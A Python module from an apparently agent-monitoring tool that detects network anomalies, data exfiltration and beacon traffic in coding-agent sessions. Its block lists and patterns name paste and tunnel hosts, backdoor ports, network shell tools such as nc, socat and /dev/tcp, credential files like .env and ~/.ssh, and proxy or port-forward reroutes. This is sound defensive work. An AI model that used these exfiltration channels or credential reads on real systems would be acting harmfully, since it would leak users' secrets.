"""Detectors for network anomalies and data exfiltration."""

from __future__ import annotations

import functools
import ipaddress
import re
import socket
import threading
import time
from collections import Counter

from agentwatch import guard as _guard
from agentwatch._regex import TINY_BOUND, compile_linear
from agentwatch.parser.models import Action, ActionBuffer
from agentwatch.parser.security_patterns import (
    before_in_session,
    first_in_session,
    is_credential_like_path,
    is_sensitive_path,
)

from ..base import Category, SecurityDetector, Severity, Warning
from .secret_scanner import redact_truncate
from .shell_words import (
    _program,
    _words,
    blank_words,
    gaps_of,
    literal_text,
    may_redefine,
    plain_words,
    runs_code,
    shown_labels,
    shown_statements,
    statement_spans,
    without_quoted_heredoc,
)


class NetworkAnomalyDetector(SecurityDetector):
    """Detects unusual network activity patterns."""

    category = Category.NETWORK
    name = "network_anomaly"
    description = "Unusual network activity detected"

    # Known suspicious hosts/patterns
    SUSPICIOUS_HOSTS = [
        r"pastebin\.com",
        r"paste\.ee",
        r"hastebin\.com",
        r"ghostbin\.",
        r"transfer\.sh",
        r"file\.io",
        r"0x0\.st",
        r"ngrok\.io",
        r"localhost\.run",
        r"serveo\.net",
        r"webhook\.site",
        r"requestbin\.",
        r"pipedream\.net",
    ]

    # Suspicious ports
    SUSPICIOUS_PORTS = {
        4444,   # Metasploit default
        5555,   # Common backdoor
        6666,   # IRC/backdoor
        6667,   # IRC
        8080,   # Common proxy
        9001,   # Tor
        31337,  # Elite/backdoor
    }

    def __init__(self):
        self._host_pattern = compile_linear(
            "|".join(self.SUSPICIOUS_HOSTS),
            re.IGNORECASE
        )

    def check(self, buffer: ActionBuffer) -> Warning | None:
        recent = buffer.last(20)

        for action in recent:
            # Check for suspicious hosts
            if action.network_host:
                if self._host_pattern.search(action.network_host):
                    return Warning(
                        category=self.category,
                        severity=Severity.HIGH,
                        signal="suspicious_host",
                        message=f"Connection to suspicious host: {action.network_host}",
                        details={
                            "host": action.network_host,
                            "port": action.network_port,
                        },
                    )

            # Check for suspicious ports
            if action.network_port and action.network_port in self.SUSPICIOUS_PORTS:
                return Warning(
                    category=self.category,
                    severity=Severity.HIGH,
                    signal="suspicious_port",
                    message=f"Connection to suspicious port: {action.network_port}",
                    details={
                        "host": action.network_host,
                        "port": action.network_port,
                    },
                )

            # Check commands for network activity
            if action.command:
                cmd = action.command.lower()
                if any(x in cmd for x in ["curl", "wget", "nc ", "ncat"]):
                    # Check if posting data somewhere
                    if any(x in cmd for x in ["-d ", "--data", "-X POST", "| curl"]):
                        return Warning(
                            category=self.category,
                            severity=Severity.MEDIUM,
                            signal="data_upload",
                            message="Data being uploaded via command line",
                            details={"command": redact_truncate(action.command, 80)},
                        )

        return None


# exfil_pattern is lowered to MEDIUM only for a plain docs lookup (Sprint 50).
# Exact, case-sensitive tool names: Claude Code's built-ins are spelled exactly
# so; any other spelling (an MCP or plugin tool) is unknown and stays HIGH.
# Each maps to the only input keys it may carry and the key that holds the
# text sent out (WebFetch's URL, WebSearch's query: a query reaches the search
# provider, so it can carry file contents and gets the same rules as a URL).
_DOCS_TOOLS = {
    "WebFetch": ("url", frozenset({"url", "prompt"})),
    "WebSearch": ("query", frozenset({"query", "allowed_domains", "blocked_domains"})),
}
_DOCS_TEXT_MAX = 200
_DOCS_PROMPT_MAX = 500  # WebFetch's prompt goes to a model with the page
# Query strings, fragments, userinfo, percent-encoding (non-ASCII is checked
# separately): each is a way to pack data into a URL or query.
_DOCS_FORBIDDEN = "?#@%"
# A volume cap, not a character cap: more than this many lookups in the
# window looks like a channel, not a docs lookup, and stays HIGH.
_DOCS_MAX_LOOKUPS = 2

# Credential files kept HIGH in a docs window on top of is_sensitive_path /
# is_credential_like_path. Exact strings only (lowercased, "/" separators):
# a file name, or a path suffix that must start at a directory boundary.
_DOCS_CREDENTIAL_NAMES = frozenset({
    ".env", ".pgpass", ".git-credentials", ".my.cnf", ".boto", ".s3cfg",
    "credentials.tfrc.json", ".terraformrc",
    # credential directories named on their own (a Grep/Glob path, `ls ~/.ssh`)
    ".ssh", ".gnupg", ".aws",
})
_DOCS_CREDENTIAL_SUFFIXES = (".docker/config.json", ".kube/config")
# .env.<anything> is a credential file, except these committed templates
# (exact suffixes). The benchmark docs session reads .env.example.
_DOCS_ENV_TEMPLATES = frozenset({".env.example", ".env.sample", ".env.template"})


def _norm_path(path: str) -> str:
    """"/" separators; the final component cut at its first ":" (an NTFS
    stream, `.env::$DATA`) and stripped of trailing spaces and dots, which
    Windows ignores (`.env ` opens .env). A drive letter (`C:/`) is the
    first component, so it is kept."""
    head, sep, last = path.replace("\\", "/").rpartition("/")
    return head + sep + last.split(":", 1)[0].rstrip(" .")


def _is_docs_credential_file(path: str) -> bool:
    """Exact names and suffixes. *path* must already be _norm_path'ed."""
    norm = path.lower()
    name = norm.rsplit("/", 1)[-1]
    if name in _DOCS_CREDENTIAL_NAMES:
        return True
    # .env, .env.local, a `.env*` glob: any name starting with .env except
    # the committed templates (exact names).
    bare = name.strip("*")
    if bare.startswith(".env") and bare not in _DOCS_ENV_TEMPLATES:
        return True
    return any(
        norm == suffix or norm.endswith("/" + suffix) for suffix in _DOCS_CREDENTIAL_SUFFIXES
    )


# Size caps, checked before any regex: the regex lists (auth.*\.json, ...)
# are superlinear on long text, so anything longer blocks the lowering
# without being matched.
_DOCS_TOKEN_MAX = 1024  # one path, token or Grep/Glob value (cost grows with its square)
_DOCS_COMMAND_MAX = 64 * 1024  # one command or Grep/Glob field, before splitting


def _is_credential_text(text: str) -> bool:
    """credential_access's patterns (is_credential_like_path, which also
    matches the Windows form of every part, #268; code_files: a word in a
    source file's name still counts here, so no lowering changes) on the raw text and on
    _norm_path's form (directory parts kept whole, so nothing matched before
    #268 is lost), and the exact names above on _norm_path's form. Text over
    _DOCS_TOKEN_MAX counts as a hit (no regex)."""
    if len(text) > _DOCS_TOKEN_MAX:
        return True
    norm = _norm_path(text)
    if _is_docs_credential_file(norm):
        return True
    forms = (text,) if norm == text else (text, norm)
    return any(is_credential_like_path(t, code_files=True) for t in forms)


# A shell command can reach the network without a network_host (the Claude
# Code parser sets one only from a tool's `url`), so a command in the window
# that names a URL or a network client keeps the finding HIGH. This only ever
# blocks the lowering; exact token matches (basename, ".exe" dropped), no regex.
_DOCS_NET_CLIENTS = frozenset({
    "curl", "wget", "nc", "ncat", "netcat", "socat", "telnet", "ftp", "sftp",
    "scp", "rsync", "ssh", "http", "https", "invoke-webrequest", "invoke-restmethod",
    "iwr", "irm",
})
_DOCS_TOKEN_STRIP = "\"'`$();|&<>{}"
# Every split character becomes a space, so glued punctuation separates
# words (`a|nc`, `make&&curl`, `x=$(curl`, `.pgpass>/tmp/x`, `--f=README`).
_DOCS_SPLIT = str.maketrans({c: " " for c in _DOCS_TOKEN_STRIP + "=,"})
# Environment dumps (exact basenames): printenv, /proc/<pid>/environ.
# `env` and `set` are deliberately not listed.
_DOCS_ENV_DUMPS = frozenset({"printenv", "environ"})


def _tokens(text: str) -> list[str]:
    """Words of *text* split on whitespace and on every _DOCS_SPLIT
    character. Not shell parsing: only used to block the lowering."""
    return text.translate(_DOCS_SPLIT).split()


def _basename(token: str) -> str:
    word = token.replace("\\", "/").rsplit("/", 1)[-1].lower()
    return word[:-4] if word.endswith(".exe") else word


def _command_may_reach_network(command: str) -> bool:
    if "://" in command or "/dev/tcp/" in command or "/dev/udp/" in command:
        return True  # a URL, or bash's network redirection
    return any(_basename(token) in _DOCS_NET_CLIENTS for token in _tokens(command))


def _plain_text(text: object) -> bool:
    return (
        isinstance(text, str)
        and 0 < len(text) <= _DOCS_TEXT_MAX
        and text.isascii()
        and not any(c in text for c in _DOCS_FORBIDDEN)
    )


def _is_docs_lookup(action: Action) -> bool:
    """A WebFetch/WebSearch whose outgoing text is short and plain."""
    spec = _DOCS_TOOLS.get(action.tool_name)
    raw = action.raw if isinstance(action.raw, dict) else {}
    tool_input = raw.get("input")
    if spec is None or not isinstance(tool_input, dict):
        return False
    key, allowed = spec
    if not set(tool_input) <= allowed:
        return False
    text = tool_input.get(key)
    if not _plain_text(text):
        return False
    if key == "url" and not text.lower().startswith(("https://", "http://")):
        return False
    prompt = tool_input.get("prompt")
    return prompt is None or (isinstance(prompt, str) and len(prompt) <= _DOCS_PROMPT_MAX)


_SEARCH_TOOLS = frozenset({"Grep", "Glob"})
_SEARCH_FIELDS = ("glob", "path", "pattern")


def _text_names_credentials(text: str) -> bool:
    """A command or Grep/Glob field: over _DOCS_COMMAND_MAX, or any word is a
    credential path or an environment dump."""
    if len(text) > _DOCS_COMMAND_MAX:
        return True
    return any(
        _basename(t) in _DOCS_ENV_DUMPS or _is_credential_text(t) for t in _tokens(text)
    )


def _search_targets_credentials(action: Action) -> bool:
    """A Grep/Glob whose glob, path or pattern names a credential file."""
    if action.tool_name not in _SEARCH_TOOLS:
        return False
    raw = action.raw if isinstance(action.raw, dict) else {}
    tool_input = raw.get("input")
    if not isinstance(tool_input, dict):
        return False
    return any(
        isinstance(value, str) and _text_names_credentials(value)
        for value in (tool_input.get(field) for field in _SEARCH_FIELDS)
    )


def _touches_credentials(action: Action) -> bool:
    """The action's file path, command words or Grep/Glob target name a
    credential (or dump the environment). Every input is size-capped first."""
    path = action.file_path
    if isinstance(path, str) and path and _is_credential_text(path):
        return True
    command = action.command
    if isinstance(command, str) and _text_names_credentials(command):
        return True  # `cat .env`, `base64 .env`, `printenv`
    return _search_targets_credentials(action)


def _examined_chars(action: Action) -> int:
    """Characters _touches_credentials would read for *action*."""
    raw = action.raw if isinstance(action.raw, dict) else {}
    tool_input = raw.get("input") if action.tool_name in _SEARCH_TOOLS else None
    fields = (
        [tool_input.get(f) for f in _SEARCH_FIELDS] if isinstance(tool_input, dict) else []
    )
    return sum(
        len(text) for text in (action.file_path, action.command, *fields)
        if isinstance(text, str)
    )


# Per check, the whole-buffer credential scan reads at most this many
# characters of actions it has not seen before; past it, the lowering is
# blocked (a buffer of crafted 64 KB commands would otherwise take minutes).
_DOCS_SCAN_BUDGET = 2 * 1024 * 1024


def _docs_lookup_window(recent: list[Action]) -> bool:
    """Every network action is a docs lookup, there are at most
    _DOCS_MAX_LOOKUPS of them, no MCP tool ran and no command may reach the
    network. Credential reads are checked over the whole session by
    DataExfiltrationDetector._session_touches_credentials.
    """
    lookups = 0
    for action in recent:
        if isinstance(action.tool_name, str) and action.tool_name.startswith("mcp__"):
            return False  # an MCP tool can read or send anything
        command = action.command
        if isinstance(command, str):
            if len(command) > _DOCS_COMMAND_MAX or _command_may_reach_network(command):
                return False
        if action.is_network:
            if not _is_docs_lookup(action):
                return False
            lookups += 1
    return lookups <= _DOCS_MAX_LOOKUPS


class DataExfiltrationDetector(SecurityDetector):
    """Detects patterns consistent with data exfiltration."""

    category = Category.EXFILTRATION
    name = "data_exfiltration"
    description = "Potential data exfiltration detected"

    def __init__(self, window: int = 30):
        self.window = window
        # id(action) -> (action, _touches_credentials verdict): each action is
        # checked once. The action is kept so a reused id never matches.
        self._seen: dict[int, tuple[Action, bool]] = {}

    def _session_touches_credentials(self, buffer: ActionBuffer) -> bool:
        """Any action still in the buffer (the window and before it) names a
        credential: file path, command words or Grep/Glob target. Also True
        when the actions not yet cached exceed _DOCS_SCAN_BUDGET characters
        (the verdicts computed so far are kept, so later checks progress)."""
        seen: dict[int, tuple[Action, bool]] = {}
        hit = False
        budget = _DOCS_SCAN_BUDGET
        for action in buffer.actions:
            kept = self._seen.get(id(action))
            if kept is not None and kept[0] is action:
                verdict = kept[1]
            else:
                budget -= _examined_chars(action)
                if budget < 0:
                    self._seen.update(seen)
                    return True
                verdict = _touches_credentials(action)
            seen[id(action)] = (action, verdict)
            hit = hit or verdict
        self._seen = seen
        return hit

    def check(self, buffer: ActionBuffer) -> Warning | None:
        # Any session length (no warm-up: short CI and `claude -p` runs are
        # checked too); the window is the same.
        recent = buffer.last(self.window)

        # Pattern: Multiple file reads followed by network activity
        file_reads = []
        network_after_reads = False

        for action in recent:
            if action.is_file_read and action.file_path:
                file_reads.append(action.file_path)

            if file_reads and action.is_network:
                network_after_reads = True
                break

        if network_after_reads and len(file_reads) >= 3:
            details = {"files_read": file_reads[:5], "file_count": len(file_reads)}
            severity = Severity.HIGH
            # A credential read anywhere earlier in the session (outside the
            # window too) keeps it HIGH.
            if (
                buffer.stats.credential_accesses == 0
                and _docs_lookup_window(recent)
                and not self._session_touches_credentials(buffer)
            ):
                severity = Severity.MEDIUM
                details["lowered"] = "docs_lookup"
            return Warning(
                category=self.category,
                severity=severity,
                signal="exfil_pattern",
                message=f"Network activity after reading {len(file_reads)} files",
                details=details,
            )

        # Pattern: Large data in outgoing messages
        for action in recent:
            if action.outgoing_data and len(action.outgoing_data) > 10000:
                return Warning(
                    category=self.category,
                    severity=Severity.MEDIUM,
                    signal="large_outgoing",
                    message=f"Large data payload ({len(action.outgoing_data)} bytes) in output",
                    details={"size_bytes": len(action.outgoing_data)},
                )

        return None


_OPTIONAL_GAP = r"(?:.*[^\w\n])?"


def beacon_split(patterns: list[str]) -> str:
    """C2CommunicationDetector's no-RE2 fallback form: `X(?:.*Y)?Z` as
    `X.*YZ|XZ`. The same matches and spans: `?` is greedy, so `re` tries the
    group first, then without it, at the same start; the split fallback
    breaks a tie at one start toward the earlier alternative."""
    out = []
    for p in patterns:
        if _OPTIONAL_GAP in p:
            out += [p.replace(_OPTIONAL_GAP, r".*[^\w\n]"), p.replace(_OPTIONAL_GAP, "")]
        else:
            out.append(p)
    return "|".join(out)


# A beacon-pattern command is judged by its network clients (round 3, board
# 2026-12-18 "judge by meaning"): read with the command guard's shell reader,
# every curl / wget / nc it runs must name only loopback hosts (localhost,
# 127.x, ::1, 0.0.0.0; a private LAN literal lowers the finding to MEDIUM
# instead) with listed options, and nothing in it or earlier in the session
# reroutes loopback (_session_rerouted). Other programs in the command do not
# matter (`cd`, `export PATH=...:$PATH`, `pnpm dev &`, `cat log`), except
# those that reach the network themselves or run text we cannot judge
# (_KEEP_PROGRAMS, a `$` program). Fail closed: a command over MAX_PARSE, one
# the reader cannot parse, a program word the reader did not judge (quoted,
# piped to xargs, in a comment; but not an option's value or a label that only
# reaches the transcript: _without_values), any URL to another host, or any
# of _BEACON_UNSAFE_TEXT keeps the finding.
_BEACON_SAFE_MAX = _guard.MAX_PARSE  # the guard's own reader limit (20,000 chars)
_BEACON_UNSAFE_TEXT = (
    "/dev/tcp", "/dev/udp", "curlrc", "wgetrc", "curl_home", "cron", "socket", "urlopen",
    "urllib", "requests.", "http.client", "httpx", "aiohttp", "fetch(", "xmlhttprequest",
    "net.connect", "websocket", "mkfifo",
)
_JUDGED_CLIENTS = frozenset({"curl", "wget", "nc", "ncat", "netcat"})
# Programs that reach the network on their own, or run other text: never
# judged, the finding stays.
_KEEP_PROGRAMS = frozenset({
    "ssh", "scp", "sftp", "rsync", "socat", "telnet", "dig", "nslookup", "host", "drill",
    "gh", "http", "https", "xh", "httpie", "aria2c", "lynx", "links", "w3m", "ftp", "tftp",
    "websocat", "grpcurl", "openssl", "invoke-webrequest", "invoke-restmethod", "iwr", "irm",
    "ping", "nmap", "sendmail", "mail", "curlie", "eval", "source", ".", "xargs",
    "parallel", "watch", "busybox", "autossh", "sshpass", "proxychains", "proxychains4",
    "torsocks", "tsocks",
})
_SHELL_PROGRAMS = frozenset({"sh", "bash", "zsh", "dash", "ksh", "mksh"})
_INTERPRETER = compile_linear(
    r"(?:python|pypy)[0-9.]*|node(?:js)?|perl[0-9.]*|ruby[0-9.]*|php[0-9.]*|deno|bun|osascript"
)
_INLINE_CODE = frozenset({"-c", "-e", "-E", "--eval", "-r", "-p", "--print", "eval"})
# Options taken by name: (no value, with a value).
_CURL_SHORT = (frozenset("sSfLIikvg46NOGj"), frozenset("owmXHAue"))
_CURL_LONG = (
    frozenset({"--silent", "--show-error", "--fail", "--fail-with-body", "--location",
               "--head", "--include", "--insecure", "--verbose", "--globoff", "--compressed",
               "--no-progress-meter", "--retry-connrefused", "--remote-name", "--ipv4",
               "--ipv6", "--no-buffer", "--http1.1", "--http2", "--no-keepalive",
               "--fail-early", "--show-headers", "--get"}),
    frozenset({"--output", "--write-out", "--max-time", "--connect-timeout", "--retry",
               "--retry-delay", "--retry-max-time", "--request", "--header", "--user-agent",
               "--user", "--referer"}),
)
_WGET_SHORT = (frozenset("qSv"), frozenset("OoTt"))
_WGET_LONG = (
    frozenset({"--quiet", "--spider", "--server-response", "--no-verbose",
               "--no-check-certificate"}),
    frozenset({"--output-document", "--tries", "--timeout", "--output-file"}),
)
_NC_SHORT = (frozenset("zvnuN46"), frozenset("wqi"))
_URL_PORT = compile_linear(r"(?::(?:\d{1,5}|\$[A-Za-z_]\w*|\$\{[A-Za-z_]\w*\})?)?")
_URL_TEXT = compile_linear(r"[A-Za-z][A-Za-z0-9+.-]{0,15}://[^\s'\"<>|;&()`]*")
_NC_PORT = compile_linear(r"\d{1,5}(?:-\d{1,5})?")


def _host_kind(host: str) -> str | None:
    """"loop" for a loopback literal, "lan" for a private IPv4 literal (10/8,
    172.16/12, 192.168/16), else None."""
    if _loopback_host(host):
        return "loop"
    try:
        ip = ipaddress.IPv4Address(host)
    except ValueError:
        return None
    if any(ip in ipaddress.IPv4Network(n) for n in ("10.0.0.0/8", "172.16.0.0/12",
                                                    "192.168.0.0/16")):
        return "lan"
    return None


def _url_target(word: str) -> str | None:
    """_host_kind of the host a curl / wget operand names (`localhost:3000`,
    `http://127.0.0.1:${PORT}/x`): no other scheme, no `@`, no second `://`,
    no `$` or brace in the host (a `$NAME` port is read), else None."""
    low = word.lower()
    if "://" in word:
        if not low.startswith(("http://", "https://")):
            return None
        word = word.split("://", 1)[1]
    if "@" in word or not word:
        return None
    if "://" in word:
        # A URL inside the query (`?ws=ws://127.0.0.1:9222`): the request
        # goes to the first host, but a server may follow the inner one, so
        # each inner host must be local too (`?u=http://evil.com` stays).
        inner_kinds = [_url_target("http://" + part) for part in word.split("://")[1:]]
        outer = _url_target(word.split("://", 1)[0].rsplit("=", 1)[0].split("?", 1)[0])
        kinds = [outer, *inner_kinds]
        if any(k is None for k in kinds):
            return None
        return "lan" if "lan" in kinds else "loop"
    end = len(word)
    for c in "/?#":
        k = word.find(c)
        if k >= 0:
            end = min(end, k)
    authority = word[:end]
    if authority.startswith("["):
        close = authority.find("]")
        if close < 0:
            return None
        host, rest = authority[:close + 1], authority[close + 1:]
    else:
        host, _, port = authority.partition(":")
        rest = ":" + port if _ else ""
    if not host or any(c in host for c in "$`{}\\") or not _URL_PORT.fullmatch(rest):
        return None
    return _host_kind(host)


def _client_kinds(args: list[str], short, long, nc: bool = False,
                  values: list[int] | None = None) -> list[str] | None:
    """The _host_kind of each target of a curl / wget / nc call when every
    option is on its list and every target is loopback or LAN (at least
    one), else None. *values* gets the index of each word holding an
    option's value (`-w X`, `-wX`, `--write-out=X`)."""
    kinds: list[str] = []
    skip = False
    values = [] if values is None else values
    for i, a in enumerate(args):
        if skip:
            skip = False
            continue
        if _guard._REDIR.fullmatch(a):
            skip = True  # a redirection's target (`>/dev/null`)
            continue
        if a.isdigit() and i + 1 < len(args) and _guard._REDIR.fullmatch(args[i + 1]):
            continue
        if a.startswith("--"):
            name, eq, _ = a.partition("=")
            if name in long[0] and not eq:
                continue
            if name in long[1]:
                skip = not eq
                values.append(i + skip)
                continue
            return None
        if a.startswith("-") and len(a) > 1:
            for k, ch in enumerate(a[1:], 1):
                if ch in short[0]:
                    continue
                if ch in short[1]:
                    skip = k == len(a) - 1  # the value is the next word
                    values.append(i + skip)
                    break
                return None
            continue
        if nc and kinds:
            if not _NC_PORT.fullmatch(a):
                return None
            continue
        kind = _host_kind(a) if nc else _url_target(a)
        if kind is None:
            return None
        kinds.append(kind)
    return kinds if kinds and not skip else None


@functools.lru_cache(maxsize=32)
def _read(command: str) -> tuple[tuple[str, ...], tuple[tuple[str, ...], ...]] | None:
    """(tokens, simple commands) of *command* as the command guard reads it
    (comments cut, shlex split); None when it cannot be read. Cached: the
    beacon check and the reroute check read the same command."""
    from .supply_chain import _GUARD_LOCK

    try:
        with _GUARD_LOCK:
            text = _guard._Scan(command).result()[0]
            tokens = _guard._tokens(text)
            simple = _guard._simple_commands(tokens)
    except Exception:
        return None
    return tuple(tokens), tuple(tuple(a) for a, _ in simple)


def _commands(command: str) -> list[list[str]] | None:
    """The simple commands of *command* (_read), each from its program on
    (_strip_prefixes); None when it cannot be read."""
    read = _read(command)
    if read is None:
        return None
    return [_guard._strip_prefixes(list(a)) for a in read[1]]


def _judge_clients(command: str, depth: int, kinds: list[str]) -> int | None:
    """Judged client calls in *command* (shell `-c` scripts read too, depth
    2), their target kinds added to *kinds*; None when one is not judged
    safe or a program keeps the finding."""
    commands = _commands(command)
    if commands is None:
        return None
    judged = 0
    for argv in commands:
        if not argv:
            continue
        prog = _program(argv[0])
        if "$" in argv[0] or "`" in argv[0] or prog in _KEEP_PROGRAMS:
            return None
        if prog in _SHELL_PROGRAMS and "-c" in argv:
            k = argv.index("-c")
            if depth >= 2 or k + 1 >= len(argv):
                return None
            inner = _judge_clients(argv[k + 1], depth + 1, kinds)
            if inner is None:
                return None
            judged += inner
            continue
        if _INTERPRETER.fullmatch(prog) and any(a in _INLINE_CODE for a in argv[1:]):
            return None  # inline code (`python3 -c ...`): may reach the network itself
        if prog not in _JUDGED_CLIENTS:
            continue
        if prog == "curl":
            got = _client_kinds(argv[1:], _CURL_SHORT, _CURL_LONG)
        elif prog == "wget":
            got = _client_kinds(argv[1:], _WGET_SHORT, _WGET_LONG)
        else:
            got = _client_kinds(argv[1:], _NC_SHORT, (frozenset(), frozenset()), nc=True)
        if got is None:
            return None
        kinds.extend(got)
        judged += 1
    return judged


@functools.lru_cache(maxsize=32)
def _without_values(command: str) -> str:
    """*command* with the words that are data, not programs, blanked: the
    option values of its curl / wget calls and its `echo` labels, each only
    when the statement's output reaches nothing but the transcript (`curl -w
    'ssh h' URL | sh` runs its label) and no substitution runs in it. A curl
    value is literal (no `$`) and writes no file (`%output{f}`)."""
    statements = statement_spans(command)
    if not statements or may_redefine(command, statements):
        return command
    data = shown_labels(command, statements)
    for s in shown_statements(command, statements):
        k, prog = s.program() or (0, "")
        if prog in ("curl", "wget"):
            options = (_CURL_SHORT, _CURL_LONG) if prog == "curl" else (_WGET_SHORT, _WGET_LONG)
            args, values = s.words[k + 1:], []
            _client_kinds([w.text for w in args], *options, values=values)
            data += [args[i] for i in values if i < len(args) and "%output" not in args[i].text
                     and "$" not in command[args[i].start:args[i].end]
                     and not runs_code(args[i], command)]
    return blank_words(command, sorted(data, key=lambda w: w.start))


# `gh` beside a local poll (board 2026-12-24): these subcommands lower the
# finding to MEDIUM, never drop it. Any other (`api`, `gist`, ...) keeps it.
_GH_SUBCOMMANDS = frozenset({"pr", "issue", "run"})


def _is_gh(statement, text: str) -> bool:
    raw = [text[w.start:w.end] for w in plain_words(statement, text)[:2]]
    return len(raw) == 2 and raw[0] == "gh" and raw[1] in _GH_SUBCOMMANDS


def _plain_gh(words, text: str) -> bool:
    """The words of a `gh pr|issue|run` are literal text, name no credential
    file and no host but github.com."""
    for i, w in enumerate(words):
        if not literal_text(w, text):
            return False
        if any(c.isspace() for c in w.text):
            continue  # a title or a body
        if is_sensitive_path(w.text) or (
                "://" in w.text and not w.text.startswith("https://github.com/")):
            return False
        if w.text.startswith(("-R", "--repo")):  # HOST/OWNER/REPO
            value = w.text + (words[i + 1].text if i + 1 < len(words) else "")
            if value.count("/") > 1:
                return False
    return True


@functools.lru_cache(maxsize=32)
def _without_gh(command: str) -> str | None:
    """*command* with its `gh pr|issue|run` calls (_plain_gh) and their quoted
    heredoc bodies blanked: what is left to judge. None when there is none,
    or when one gets its input from another program or a file, passes its
    output on (`gh pr view ... | sh`), or the reader is unsure."""
    if "gh" not in command or "GH_" in command or len(command) > _BEACON_SAFE_MAX:
        return None
    statements = statement_spans(command)
    for k in range(len(statements or ())):  # same length: the other spans hold
        if _is_gh(statements[k], command):
            command = without_quoted_heredoc(command, statements[k])
    statements = statement_spans(command)
    if not statements or may_redefine(command, statements):
        return None
    shown = {id(s) for s in shown_statements(command, statements)}
    gaps = gaps_of(command, statements)
    calls = []
    for k, s in enumerate(statements):
        if _is_gh(s, command):
            fed = k and "|" in gaps[k - 1].replace("||", "")
            if fed or id(s) not in shown or not _plain_gh(s.words, command):
                return None
            calls += s.words
    return blank_words(command, calls) if calls else None


def local_poll_kind(command: str) -> str | None:
    """"loop" when *command*'s network clients all name loopback hosts,
    "lan" when some name a private LAN literal (the rest loopback), else
    None (the finding stays CRITICAL). See the block comment above; the
    session's reroutes are checked by the caller."""
    if not isinstance(command, str) or not command or len(command) > _BEACON_SAFE_MAX:
        return None
    low = command.lower()
    if any(t in low for t in _BEACON_UNSAFE_TEXT):
        return None
    words = _words(_without_values(command))
    if sum(1 for w in words if _program(w) in _JUDGED_CLIENTS) == 0:
        return None
    if any(_program(w) in _KEEP_PROGRAMS - {".", "host", "watch", "mail", "links"}
           for w in words):
        return None  # anywhere: quoted, commented, after xargs
    kinds: list[str] = []
    for m in _URL_TEXT.finditer(command):
        kind = _url_target(m.group(0).rstrip(".,"))
        if kind is None:
            return None
        kinds.append(kind)
    judged = _judge_clients(command, 0, kinds)
    if not judged or judged != sum(1 for w in words if _program(w) in _JUDGED_CLIENTS):
        return None
    return "lan" if "lan" in kinds else "loop"


# Earlier actions (or this one) that make a loopback URL reach elsewhere: a
# client config file, the hosts file, a file under .ssh, an ssh config, a
# forwarder (socat, kubectl port-forward, netsh portproxy, autossh, ...),
# proxy settings (`http_proxy`, `https_proxy`, `all_proxy`, any case), a
# proxy wrapper. Parsed (_parsed_reroute): curl / wget proxy options, an nc
# / ncat that listens or relays, an ssh that forwards, goes to the
# background, multiplexes or reads another config. Not a reroute: `docker
# run -p` (publishes a port into the container) and a foreground `ssh host
# cmd` (round 3, F2). A relay the agent wrote itself (`node relay.js &`)
# cannot be listed.
_REROUTE_TEXT = compile_linear(
    r"curlrc|wgetrc|curl_home|etc[/\\]+hosts|socat|port-?forward|portproxy|autossh"
    r"|sshuttle|chisel|ngrok|iptables|\bnft\b|proxychains|torsocks|tsocks|redsocks"
    r"|(?:http|https|all|ftp|socks)_proxy"
    r"|(?:local|remote|dynamic)forward|ssh_config|[/\\]\.ssh[/\\]|^\.ssh[/\\]",
    re.IGNORECASE,
)
_PROXY_LONG = ("--proxy", "--socks4", "--socks5", "--preproxy", "--connect-to", "--resolve")
_SSH_VALUE = frozenset("BbcDEeFIiJLlmOoPpQRSWw")
_SSH_REROUTE = frozenset("LRDwfNMSoFJWO")
_BACKGROUND_WORDS = frozenset({"nohup", "setsid", "disown", "screen", "tmux", "daemonize",
                               "start-stop-daemon", "systemd-run"})


def _ssh_reroutes(args: list[str]) -> bool:
    """ssh *args* (after the program) forward, background, multiplex or read
    another config (-L -R -D -w -W -f -N -M -S -O -o -F -J), or hold a `$`
    or backtick before the remote command. OpenSSH reads options before and
    right after the destination; the next word starts the remote command."""
    skip = False
    seen = 0
    for a in args:
        if skip:
            skip = False
            continue
        if "$" in a or "`" in a:
            return True
        if a == "--":
            return False
        if a.startswith("-") and len(a) > 1:
            for k, ch in enumerate(a[1:], 1):
                if ch in _SSH_REROUTE or not ch.isalnum():
                    return True
                if ch in _SSH_VALUE:
                    skip = k == len(a) - 1
                    break
            continue
        seen += 1
        if seen == 2:
            return False
    return skip


# Longest command read word by word for reroutes (the guard's reader takes
# up to MAX_PARSE); past it a client word counts as a reroute.
_REROUTE_READ_MAX = 64 * 1024


def _argv_reroutes(argv: list[str]) -> bool:
    """One simple command's words: the first ssh / curl / wget / nc word in
    it (after a wrapper too: `sudo ssh`, `sshpass -p x ssh`) is read once."""
    for i, w in enumerate(argv):
        prog = _program(w) if len(w) <= 64 else ""
        if prog not in ("ssh", "curl", "wget", "nc", "ncat", "netcat"):
            continue
        rest = argv[i + 1:]
        if prog == "ssh":
            return _ssh_reroutes(rest)
        if prog in ("curl", "wget"):
            return any(a.startswith(_PROXY_LONG) or (prog == "curl" and _short_x(a))
                       for a in rest)
        # nc / ncat / netcat: listens, relays or runs a program (-l, -e, -c, -k, ...)
        return _client_kinds(rest, _NC_SHORT, (frozenset(), frozenset()), nc=True) is None \
            and any(a[:1] == "-" for a in rest)
    return False


def _short_x(word: str) -> bool:
    return word[:1] == "-" and word[1:2] != "-" and "x" in word


def _parsed_reroute(command: str, depth: int = 0) -> bool:
    low = command.lower()
    if not any(c in low for c in ("ssh", "curl", "wget", "nc")):
        return False
    if len(command) > _REROUTE_READ_MAX:
        return True  # a client word in text too long to read: fail closed
    words = _words(command)
    if not any(_program(w) in ("ssh", "curl", "wget", "nc", "ncat", "netcat") for w in words):
        return False
    ssh = any(_program(w) == "ssh" for w in words)
    read = _read(command) if len(command) <= _BEACON_SAFE_MAX else None
    if read is not None:
        tokens, simple = list(read[0]), [list(a) for a in read[1]]
    else:
        # Too long for the guard's reader, or unbalanced quotes (a heredoc
        # body, a stray apostrophe): read with shell_words' word split
        # instead (every word, every statement); an ssh fails closed.
        if ssh:
            return True
        tokens = words
        simple, start = [], 0
        for i, w in enumerate(words + [";"]):
            if w in (";", "&", "|"):
                simple.append(words[start:i])
                start = i + 1
    if ssh and ("&" in tokens or any(_program(w) in _BACKGROUND_WORDS for w in words)):
        return True
    for argv in simple:
        if _argv_reroutes(argv):
            return True
        if depth < 2 and any(
                _parsed_reroute(a, depth + 1) for a in argv if any(c.isspace() for c in a)):
            return True
    return False


def _reroutes(action) -> bool:
    for text in (action.command, action.file_path):
        if not isinstance(text, str) or not text:
            continue
        command = text is action.command
        if command:
            text = _without_gh(text) or text  # a PR body is text
        if _REROUTE_TEXT.search(text):
            return True
        if command and _parsed_reroute(text):
            return True
    return False


